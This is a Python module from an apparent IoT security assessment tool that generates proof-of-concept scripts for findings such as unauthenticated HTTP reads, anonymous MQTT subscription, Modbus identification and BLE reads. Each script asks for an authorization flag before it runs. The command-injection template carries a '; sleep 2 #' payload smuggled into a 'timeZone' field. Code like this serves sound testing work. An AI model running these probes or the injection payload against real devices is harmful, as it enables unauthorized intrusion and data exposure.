"""PoC/exp script templates generated per finding.

Every script is standalone, prints a machine-readable ``EASEC_ORACLE`` line and
defaults to refusing execution unless the operator confirms authorization.
"""

from __future__ import annotations

import json
from typing import Any, Dict, List, Optional
from urllib.parse import urlparse

from ..models import Finding, SafetyLevel

TEMPLATE_LABELS = {
    "http_unauth_read": "HTTP 未授权读取",
    "http_cmd_injection": "HTTP 命令注入（时间盲注）",
    "mqtt_anon": "MQTT 匿名订阅",
    "ota_unsigned": "OTA 缺少签名（HTTP 明文）",
    "modbus_identify": "Modbus 无认证设备识别",
    "dds_passive": "DDS/RTPS 被动发现",
    "ble_read": "BLE 未授权读取",
}

_COMMON_NOTE = """授权声明:
  本脚本仅可用于你拥有或已获得书面授权的设备。运行前请确认目标在
  评估范围内，并遵守当地法律与设备厂商的安全披露政策。
"""


def _header(title: str, finding: Finding, target: str) -> str:
    return f'''#!/usr/bin/env python3
"""EASec generated PoC - {title}

finding: {finding.id}
check:   {finding.check_id}
title:   {finding.title}
severity:{finding.severity.value}
target:  {target or finding.target}
{_COMMON_NOTE}"""

'''

def _http_record(finding: Finding) -> Dict[str, Any]:
    records = finding.details.get("requests") or []
    for record in records:
        if record.get("matched") and record.get("url"):
            return record
    return records[0] if records else {}


def _url_parts(record: Dict[str, Any]) -> Dict[str, Any]:
    url = record.get("url") or ""
    parsed = urlparse(url)
    return {
        "scheme": parsed.scheme or "http",
        "port": parsed.port or (443 if parsed.scheme == "https" else 80),
        "path": parsed.path or "/",
        "query": parsed.query,
    }


def _expect_keys(record: Dict[str, Any]) -> List[str]:
    expect = record.get("expect") or {}
    keys = list(expect.get("json_has") or [])
    if not keys:
        try:
            body = json.loads(record.get("body_excerpt") or "{}")
            if isinstance(body, dict):
                keys = list(body.keys())[:6]
        except (json.JSONDecodeError, TypeError):
            keys = []
    return keys


def _http_unauth_read(finding: Finding, target: str) -> str:
    record = _http_record(finding)
    parts = _url_parts(record)
    script = _header(TEMPLATE_LABELS["http_unauth_read"], finding, target) + '''
import argparse
import hashlib
import json
import sys
import urllib.error
import urllib.request

DEFAULT_TARGET = "@@TARGET@@"
PORT = @@PORT@@
SCHEME = "@@SCHEME@@"
PATH = "@@PATH@@"
METHOD = "@@METHOD@@"
EXPECT_KEYS = @@EXPECT_KEYS@@


def main() -> int:
    parser = argparse.ArgumentParser(description="EASec PoC: unauthenticated read")
    parser.add_argument("--target", default=DEFAULT_TARGET)
    parser.add_argument("--port", type=int, default=PORT)
    parser.add_argument("--yes", action="store_true", help="confirm written authorization")
    args = parser.parse_args()
    if not args.yes:
        print("REFUSED: pass --yes only when you are authorized to test this device")
        return 2
    url = f"{SCHEME}://{args.target}:{args.port}{PATH}"
    request = urllib.request.Request(url, method=METHOD, headers={"User-Agent": "EASec-PoC/0.1"})
    status = None
    body = b""
    try:
        with urllib.request.urlopen(request, timeout=6) as response:
            status = response.status
            body = response.read(16384)
    except urllib.error.HTTPError as exc:
        status = exc.code
        body = exc.read(16384)
    except Exception as exc:
        print("ERROR", repr(exc))
        print("EASEC_ORACLE", json.dumps({"ok": False, "error": str(exc)}))
        return 1
    text = body.decode("utf-8", "replace")
    data = None
    try:
        data = json.loads(text)
    except (json.JSONDecodeError, UnicodeDecodeError):
        pass
    present = [key for key in EXPECT_KEYS if isinstance(data, dict) and key in data]
    ok = status in (200, 201, 202) and (not EXPECT_KEYS or len(present) == len(EXPECT_KEYS))
    print("URL", url)
    print("STATUS", status)
    print("BODY_SHA256", hashlib.sha256(body).hexdigest())
    print("BODY_EXCERPT", text[:800].replace("\\n", " "))
    print("EASEC_ORACLE", json.dumps({"ok": ok, "status": status, "keys_present": present}, ensure_ascii=False))
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
'''
    return (
        script.replace("@@TARGET@@", target or finding.target)
        .replace("@@PORT@@", str(parts["port"]))
        .replace("@@SCHEME@@", parts["scheme"])
        .replace("@@PATH@@", parts["path"])
        .replace("@@METHOD@@", str(record.get("method", "GET")))
        .replace("@@EXPECT_KEYS@@", repr(_expect_keys(record)))
    )


def _http_cmd_injection(finding: Finding, target: str) -> str:
    record = _http_record(finding)
    parts = _url_parts(record)
    body = record.get("request_body") or {"timeZone": "; sleep 2 #"}
    if not isinstance(body, dict):
        body = {"timeZone": "; sleep 2 #"}
    script = _header(TEMPLATE_LABELS["http_cmd_injection"], finding, target) + '''
import argparse
import json
import sys
import time
import urllib.error
import urllib.request

DEFAULT_TARGET = "@@TARGET@@"
PORT = @@PORT@@
SCHEME = "@@SCHEME@@"
PATH = "@@PATH@@"
BODY = @@BODY@@
DELAY_THRESHOLD = 1.5


def main() -> int:
    parser = argparse.ArgumentParser(description="EASec PoC: time-based command injection")
    parser.add_argument("--target", default=DEFAULT_TARGET)
    parser.add_argument("--port", type=int, default=PORT)
    parser.add_argument("--yes", action="store_true")
    parser.add_argument("--i-have-authorization", action="store_true")
    args = parser.parse_args()
    if not (args.yes and args.i_have_authorization):
        print("REFUSED: intrusive PoC requires --yes --i-have-authorization")
        return 2
    url = f"{SCHEME}://{args.target}:{args.port}{PATH}"
    payload = json.dumps(BODY).encode("utf-8")
    request = urllib.request.Request(
        url,
        data=payload,
        method="POST",
        headers={"Content-Type": "application/json", "User-Agent": "EASec-PoC/0.1"},
    )
    started = time.monotonic()
    status = None
    text = ""
    try:
        with urllib.request.urlopen(request, timeout=15) as response:
            status = response.status
            text = response.read(4096).decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        status = exc.code
        text = exc.read(4096).decode("utf-8", "replace")
    except Exception as exc:
        print("ERROR", repr(exc))
        print("EASEC_ORACLE", json.dumps({"ok": False, "error": str(exc)}))
        return 1
    elapsed = time.monotonic() - started
    ok = status == 200 and elapsed >= DELAY_THRESHOLD
    print("URL", url)
    print("REQUEST_BODY", json.dumps(BODY, ensure_ascii=False))
    print("STATUS", status)
    print("ELAPSED_SECONDS", round(elapsed, 3))
    print("BODY_EXCERPT", text[:400].replace("\\n", " "))
    print("EASEC_ORACLE", json.dumps({"ok": ok, "elapsed": round(elapsed, 3), "threshold": DELAY_THRESHOLD}))
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
'''
    return (
        script.replace("@@TARGET@@", target or finding.target)
        .replace("@@PORT@@", str(parts["port"]))
        .replace("@@SCHEME@@", parts["scheme"])
        .replace("@@PATH@@", parts["path"])
        .replace("@@BODY@@", repr(body))
    )


def _mqtt_anon(finding: Finding, target: str) -> str:
    probe = finding.details.get("probe") or {}
    port = int(probe.get("port") or 1883)
    topics = probe.get("topics") or ["#"]
    script = _header(TEMPLATE_LABELS["mqtt_anon"], finding, target) + '''
import argparse
import json
import socket
import struct
import sys
import time

DEFAULT_TARGET = "@@TARGET@@"
PORT = @@PORT@@
TOPICS = @@TOPICS@@


def encode_len(length: int) -> bytes:
    out = bytearray()
    while True:
        digit = length % 128
        length //= 128
        if length > 0:
            digit |= 0x80
        out.append(digit)
        if length == 0:
            return bytes(out)


def encode_str(value: str) -> bytes:
    raw = value.encode("utf-8")
    return struct.pack("!H", len(raw)) + raw


def read_packet(sock):
    header = sock.recv(1)
    if not header:
        return None
    remaining = 0
    multiplier = 1
    while True:
        digit = sock.recv(1)[0]
        remaining += (digit & 0x7F) * multiplier
        if not digit & 0x80:
            break
        multiplier *= 128
    payload = b""
    while len(payload) < remaining:
        chunk = sock.recv(remaining - len(payload))
        if not chunk:
            break
        payload += chunk
    return header[0], payload


def main() -> int:
    parser = argparse.ArgumentParser(description="EASec PoC: MQTT anonymous subscribe")
    parser.add_argument("--target", default=DEFAULT_TARGET)
    parser.add_argument("--port", type=int, default=PORT)
    parser.add_argument("--yes", action="store_true")
    args = parser.parse_args()
    if not args.yes:
        print("REFUSED: pass --yes only when you are authorized to test this device")
        return 2
    messages = []
    connected = False
    try:
        with socket.create_connection((args.target, args.port), timeout=5) as sock:
            sock.settimeout(4)
            variable = encode_str("MQTT") + bytes([4, 0x02]) + struct.pack("!H", 30)
            payload = encode_str("easec-poc")
            body = variable + payload
            sock.sendall(bytes([0x10]) + encode_len(len(body)) + body)
            packet = read_packet(sock)
            if not packet or packet[0] >> 4 != 2:
                raise RuntimeError("no CONNACK")
            connected = len(packet[1]) >= 2 and packet[1][1] == 0
            if not connected:
                raise RuntimeError(f"CONNACK code {packet[1][1] if len(packet[1]) > 1 else '?'}")
            subscribe = struct.pack("!H", 1) + b"".join(encode_str(topic) + b"\\x00" for topic in TOPICS)
            sock.sendall(bytes([0x82]) + encode_len(len(subscribe)) + subscribe)
            deadline = time.time() + 4
            while time.time() < deadline and len(messages) < 20:
                try:
                    packet = read_packet(sock)
                except socket.timeout:
                    continue
                if not packet:
                    break
                packet_type, data = packet
                if packet_type >> 4 == 3 and len(data) >= 2:
                    topic_len = struct.unpack_from("!H", data, 0)[0]
                    topic = data[2:2 + topic_len].decode("utf-8", "replace")
                    value = data[2 + topic_len:]
                    messages.append({"topic": topic, "bytes": len(value), "payload": value[:200].decode("utf-8", "replace")})
            sock.sendall(bytes([0xE0, 0x00]))
    except Exception as exc:
        print("ERROR", repr(exc))
        print("EASEC_ORACLE", json.dumps({"ok": False, "error": str(exc)}))
        return 1
    print("CONNECTED", connected)
    print("MESSAGE_COUNT", len(messages))
    for message in messages[:10]:
        print("TOPIC", message["topic"], "BYTES", message["bytes"], "PAYLOAD", message["payload"][:160])
    print("EASEC_ORACLE", json.dumps({"ok": bool(connected), "messages": len(messages), "topics": TOPICS}))
    return 0 if connected else 1


if __name__ == "__main__":
    sys.exit(main())
'''
    return (
        script.replace("@@TARGET@@", target or finding.target)
        .replace("@@PORT@@", str(port))
        .replace("@@TOPICS@@", repr(topics))
    )


def _ota_unsigned(finding: Finding, target: str) -> str:
    record = _http_record(finding)
    parts = _url_parts(record)
    port = parts["port"] or 22000
    path = parts["path"] if parts["path"] not in ("", "/") else "/ota/check"
    script = _header(TEMPLATE_LABELS["ota_unsigned"], finding, target) + '''
import argparse
import json
import sys
import urllib.error
import urllib.request

DEFAULT_TARGET = "@@TARGET@@"
PORT = @@PORT@@
PATH = "@@PATH@@"


def main() -> int:
    parser = argparse.ArgumentParser(description="EASec PoC: unsigned OTA metadata")
    parser.add_argument("--target", default=DEFAULT_TARGET)
    parser.add_argument("--port", type=int, default=PORT)
    parser.add_argument("--yes", action="store_true")
    args = parser.parse_args()
    if not args.yes:
        print("REFUSED: pass --yes only when you are authorized to test this device")
        return 2
    url = f"http://{args.target}:{args.port}{PATH}"
    try:
        with urllib.request.urlopen(url, timeout=6) as response:
            body = response.read(8192)
            status = response.status
    except urllib.error.HTTPError as exc:
        print("HTTP_ERROR", exc.code)
        print("EASEC_ORACLE", json.dumps({"ok": False, "status": exc.code}))
        return 1
    except Exception as exc:
        print("ERROR", repr(exc))
        print("EASEC_ORACLE", json.dumps({"ok": False, "error": str(exc)}))
        return 1
    try:
        data = json.loads(body.decode("utf-8", "replace"))
    except (json.JSONDecodeError, UnicodeDecodeError):
        print("BODY", body[:500])
        print("EASEC_ORACLE", json.dumps({"ok": False, "reason": "non-json"}))
        return 1
    text = json.dumps(data, ensure_ascii=False).lower()
    has_md5 = "md5" in text
    has_url = any(key in data for key in ("url", "download_url", "firmware_url")) if isinstance(data, dict) else False
    signed = any(marker in text for marker in ("signature", "signature_url", "sha256", "sm2", "rsa"))
    insecure_url = isinstance(data, dict) and str(data.get("url", "")).lower().startswith("http://")
    ok = has_md5 and has_url and not signed
    print("STATUS", status)
    print("MD5_ONLY", has_md5 and not signed)
    print("HTTP_DOWNLOAD_URL", insecure_url)
    print("METADATA", json.dumps(data, ensure_ascii=False)[:1200])
    print("EASEC_ORACLE", json.dumps({"ok": ok, "md5_only": has_md5 and not signed, "http_url": insecure_url}))
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
'''
    return (
        script.replace("@@TARGET@@", target or finding.target)
        .replace("@@PORT@@", str(port))
        .replace("@@PATH@@", path)
    )


def _modbus_identify(finding: Finding, target: str) -> str:
    device = finding.details.get("device_identification") or {}
    port = int(device.get("port") or 502)
    script = _header(TEMPLATE_LABELS["modbus_identify"], finding, target) + '''
import argparse
import json
import socket
import struct
import sys

DEFAULT_TARGET = "@@TARGET@@"
PORT = @@PORT@@
UNIT_ID = 1
OBJECT_NAMES = {
    0x00: "vendor_name", 0x01: "product_code", 0x02: "major_minor_revision",
    0x03: "vendor_url", 0x04: "product_name", 0x05: "model_name",
    0x06: "user_application_name",
}


def recv_exact(sock, length):
    data = b""
    while len(data) < length:
        chunk = sock.recv(length - len(data))
        if not chunk:
            raise OSError("connection closed")
        data += chunk
    return data


def main() -> int:
    parser = argparse.ArgumentParser(description="EASec PoC: Modbus read-only identification")
    parser.add_argument("--target", default=DEFAULT_TARGET)
    parser.add_argument("--port", type=int, default=PORT)
    parser.add_argument("--yes", action="store_true")
    args = parser.parse_args()
    if not args.yes:
        print("REFUSED: pass --yes only when you are authorized to test this device")
        return 2
    pdu = bytes([0x2B, 0x0E, 0x01, 0x00])
    request = struct.pack("!HHHB", 1, 0, len(pdu) + 1, UNIT_ID) + pdu
    try:
        with socket.create_connection((args.target, args.port), timeout=5) as sock:
            sock.settimeout(5)
            sock.sendall(request)
            header = recv_exact(sock, 7)
            transaction, protocol, length, unit_id = struct.unpack("!HHHB", header)
            body = recv_exact(sock, length - 1)
    except Exception as exc:
        print("ERROR", repr(exc))
        print("EASEC_ORACLE", json.dumps({"ok": False, "error": str(exc)}))
        return 1
    if len(body) < 7 or body[0] != 0x2B or body[1] != 0x0E:
        print("RAW", body.hex())
        print("EASEC_ORACLE", json.dumps({"ok": False, "reason": "non-identification-response"}))
        return 1
    count = body[6]
    offset = 7
    objects = {}
    for _ in range(count):
        if offset + 2 > len(body):
            break
        obj_id = body[offset]
        obj_len = body[offset + 1]
        objects[OBJECT_NAMES.get(obj_id, f"object_{obj_id}")] = body[offset + 2:offset + 2 + obj_len].decode("utf-8", "replace")
        offset += 2 + obj_len
    print("UNIT_ID", unit_id)
    print("OBJECTS", json.dumps(objects, ensure_ascii=False))
    print("EASEC_ORACLE", json.dumps({"ok": True, "objects": objects}, ensure_ascii=False))
    return 0


if __name__ == "__main__":
    sys.exit(main())
'''
    return (
        script.replace("@@TARGET@@", target or finding.target)
        .replace("@@PORT@@", str(port))
    )


def _dds_passive(finding: Finding, target: str) -> str:
    ports = []
    interface_ip = ""
    for interface in (finding.details.get("interfaces") or []):
        if interface.get("port"):
            ports.append(int(interface["port"]))
        if interface.get("interface_ip"):
            interface_ip = str(interface["interface_ip"])
    if not ports:
        ports = [7400]
    script = _header(TEMPLATE_LABELS["dds_passive"], finding, target) + '''
import argparse
import json
import socket
import struct
import sys
import time

PORTS = @@PORTS@@
INTERFACE = "@@INTERFACE@@"
MULTICAST = "239.255.0.1"


def main() -> int:
    parser = argparse.ArgumentParser(description="EASec PoC: passive DDS/RTPS discovery")
    parser.add_argument("--target", default="", help="ignored: passive listener")
    parser.add_argument("--seconds", type=float, default=5.0)
    parser.add_argument("--yes", action="store_true")
    args = parser.parse_args()
    if not args.yes:
        print("REFUSED: pass --yes only when you are authorized to observe this network")
        return 2
    total = 0
    participants = set()
    topics = set()
    for port in PORTS:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM, socket.IPPROTO_UDP)
        try:
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            sock.bind(("", port))
            try:
                interface = INTERFACE or "0.0.0.0"
                membership = struct.pack("4s4s", socket.inet_aton(MULTICAST), socket.inet_aton(interface))
                sock.setsockopt(socket.IPPROTO_IP, socket.IP_ADD_MEMBERSHIP, membership)
                if INTERFACE:
                    sock.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_IF, socket.inet_aton(INTERFACE))
            except OSError:
                pass
            sock.settimeout(0.4)
            deadline = time.time() + args.seconds
            while time.time() < deadline:
                try:
                    data, addr = sock.recvfrom(65535)
                except socket.timeout:
                    continue
                if data[:4] != b"RTPS":
                    continue
                total += 1
                participants.add(data[8:20].hex())
                import re
                for raw in re.findall(rb"[ -~]{4,60}", data):
                    text = raw.decode("ascii", "replace")
                    if any(marker in text.lower() for marker in ("rt/", "cmd", "motor", "camera", "state", "imu")):
                        topics.add(text)
        except OSError as exc:
            print("PORT_ERROR", port, repr(exc))
        finally:
            sock.close()
    print("RTPS_PACKETS", total)
    print("PARTICIPANTS", len(participants))
    print("TOPIC_STRINGS", json.dumps(sorted(topics)[:30], ensure_ascii=False))
    print("EASEC_ORACLE", json.dumps({"ok": total > 0, "packets": total, "participants": len(participants)}))
    return 0 if total > 0 else 1


if __name__ == "__main__":
    sys.exit(main())
'''
    return (
        script.replace("@@PORTS@@", repr(ports))
        .replace("@@INTERFACE@@", interface_ip)
    )


def _ble_read(finding: Finding, target: str) -> str:
    address = target or finding.target
    details = finding.details or {}
    characteristic = ""
    try:
        characteristic = details["characteristic_read"]["characteristic"]
    except (KeyError, TypeError):
        characteristic = ""
    script = _header(TEMPLATE_LABELS["ble_read"], finding, target) + '''
import argparse
import asyncio
import json
import sys

ADDRESS = "@@ADDRESS@@"
CHARACTERISTIC = "@@CHARACTERISTIC@@"


async def run(address, characteristic):
    from bleak import BleakClient  # optional dependency: pip install bleak
    async with BleakClient(address) as client:
        services = []
        for service in client.services:
            services.append({
                "uuid": str(service.uuid),
                "characteristics": [str(char.uuid) for char in service.characteristics],
            })
        data = await client.read_gatt_char(characteristic)
        return {"services": services, "value_hex": bytes(data).hex(), "bytes": len(data)}


def main() -> int:
    parser = argparse.ArgumentParser(description="EASec PoC: BLE unauthenticated read")
    parser.add_argument("--target", default=ADDRESS)
    parser.add_argument("--characteristic", default=CHARACTERISTIC)
    parser.add_argument("--yes", action="store_true")
    args = parser.parse_args()
    if not args.yes:
        print("REFUSED: pass --yes only when you are authorized to test this device")
        return 2
    try:
        result = asyncio.run(run(args.target, args.characteristic))
    except ImportError:
        print("ERROR bleak is not installed: pip install bleak")
        print("EASEC_ORACLE", json.dumps({"ok": False, "reason": "bleak-missing"}))
        return 1
    except Exception as exc:
        print("ERROR", repr(exc))
        print("EASEC_ORACLE", json.dumps({"ok": False, "error": str(exc)}))
        return 1
    print("SERVICES", json.dumps(result["services"], ensure_ascii=False))
    print("VALUE_HEX", result["value_hex"][:400])
    print("EASEC_ORACLE", json.dumps({"ok": True, "bytes": result["bytes"]}))
    return 0


if __name__ == "__main__":
    sys.exit(main())
'''
    return (
        script.replace("@@ADDRESS@@", address or "")
        .replace("@@CHARACTERISTIC@@", characteristic or "")
    )


BUILDERS = {
    "http_unauth_read": _http_unauth_read,
    "http_cmd_injection": _http_cmd_injection,
    "mqtt_anon": _mqtt_anon,
    "ota_unsigned": _ota_unsigned,
    "modbus_identify": _modbus_identify,
    "dds_passive": _dds_passive,
    "ble_read": _ble_read,
}


def build_script(template: str, finding: Finding, target: str) -> Optional[str]:
    builder = BUILDERS.get(template)
    if not builder:
        return None
    return builder(finding, target)